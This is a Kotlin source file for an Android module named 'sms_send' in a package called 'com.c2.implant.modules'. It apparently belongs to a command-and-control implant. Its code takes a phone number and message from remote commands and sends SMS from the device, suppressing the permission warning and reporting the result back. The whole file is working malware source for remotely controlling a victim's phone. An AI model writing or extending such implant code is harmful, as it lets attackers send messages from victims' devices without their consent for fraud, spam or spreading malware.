package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.telephony.SmsManager
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonObject

class SmsSendModule : Module {
    override val name = "sms_send"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val to = J.str(args, "to") ?: ""
        val body = J.str(args, "body") ?: ""
        if (to.isEmpty()) {
            return J.obj().put("status", "error").put("error", "missing_to").build()
        }
        return try {
            val sm = SmsManager.getDefault()
            val parts = sm.divideMessage(body)
            if (parts.size <= 1) sm.sendTextMessage(to, null, body, null, null)
            else sm.sendMultipartTextMessage(to, null, parts, null, null)
            J.obj().put("status", "ok").build()
        } catch (t: Throwable) {
            J.obj().put("status", "error")
                .put("error", "sms_failed:${t.message}").build()
        }
    }
}
